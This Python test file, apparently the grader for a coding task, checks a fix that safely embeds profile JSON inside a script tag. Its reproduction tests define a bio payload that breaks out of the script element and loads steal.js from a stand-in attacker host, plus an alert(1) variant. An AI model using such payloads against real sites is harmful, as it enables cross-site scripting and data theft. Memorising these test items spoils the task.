import json
import unittest

from solution import (embedded_profile, html_escaped_profile_json, naive_render_profile_page,
                      parse_scripts, render_profile_page, script_safe_json)

ATTACKER_HOST = "attacker.example.test"
# json.dumps escapes double quotes, so the attacker uses an unquoted attribute.
BREAKOUT_BIO = "Hi!</script><script src=https://" + ATTACKER_HOST + "/steal.js></script><script>"


def profile_with_bio(bio: str) -> dict:
    """A profile like the one the page embeds, with a user-controlled bio."""
    return {"user_id": 4211, "display_name": "Mira", "bio": bio}


def script_sources(page: str) -> list[str]:
    """The src attribute of every external script the browser would load."""
    sources = []
    for script in parse_scripts(page):
        source = script["attrs"].get("src")
        if source is not None:
            sources.append(source)
    return sources


class ReproduceProblem(unittest.TestCase):
    def test_bio_closes_the_script_element_and_loads_attacker_script(self):
        page = naive_render_profile_page(profile_with_bio(BREAKOUT_BIO))
        self.assertIn("https://" + ATTACKER_HOST + "/steal.js", script_sources(page))

    def test_page_gets_extra_script_elements(self):
        page = naive_render_profile_page(profile_with_bio(BREAKOUT_BIO))
        self.assertEqual(len(parse_scripts(page)), 4)

    def test_front_end_can_no_longer_read_the_profile(self):
        page = naive_render_profile_page(profile_with_bio(BREAKOUT_BIO))
        with self.assertRaises(ValueError):
            embedded_profile(page)

    def test_uppercase_closing_tag_also_breaks_out(self):
        page = naive_render_profile_page(profile_with_bio("x</SCRIPT><script>alert(1)</script>"))
        self.assertGreater(len(parse_scripts(page)), 2)

    def test_html_escaping_instead_corrupts_the_data_users_see(self):
        script_text = html_escaped_profile_json(profile_with_bio("I <3 tea & cake"))
        # The browser does not decode entities inside <script>, and the
        # escaped quotes even make it invalid JSON / JavaScript.
        with self.assertRaises(json.JSONDecodeError):
            json.loads(script_text)


class FixScriptSafeJson(unittest.TestCase):
    def test_breakout_bio_stays_inside_one_script_element(self):
        page = render_profile_page(profile_with_bio(BREAKOUT_BIO))
        self.assertEqual(len(parse_scripts(page)), 2)
        self.assertEqual(script_sources(page), ["/static/app.js"])

    def test_breakout_bio_round_trips_unchanged(self):
        profile = profile_with_bio(BREAKOUT_BIO)
        self.assertEqual(embedded_profile(render_profile_page(profile)), profile)

    def test_output_never_contains_angle_brackets_or_ampersands(self):
        text = script_safe_json({"bio": "<!-- & --> </script>"})
        for character in "<>&":
            self.assertNotIn(character, text)

    def test_html_comment_opener_is_neutralised(self):
        # "<!--" inside a script switches browsers into an escaped parsing
        # state that can swallow the real </script> tag.
        self.assertNotIn("<!--", script_safe_json("<!--<script>"))

    def test_line_separators_are_escaped_for_old_javascript_engines(self):
        text = script_safe_json("line break here")
        self.assertNotIn(" ", text)
        self.assertNotIn(" ", text)
        self.assertEqual(json.loads(text), "line break here")

    def test_ordinary_text_and_emoji_are_left_readable(self):
        self.assertEqual(script_safe_json({"bio": "Café ☕"}), '{"bio": "Café ☕"}')

    def test_ampersand_and_heart_round_trip_exactly(self):
        profile = profile_with_bio("I <3 tea & cake")
        self.assertEqual(embedded_profile(render_profile_page(profile)), profile)

    def test_nested_values_are_escaped_too(self):
        value = {"links": [{"title": "</script>"}], "tags": ["<b>"]}
        text = script_safe_json(value)
        self.assertNotIn("<", text)
        self.assertEqual(json.loads(text), value)


if __name__ == "__main__":
    unittest.main()
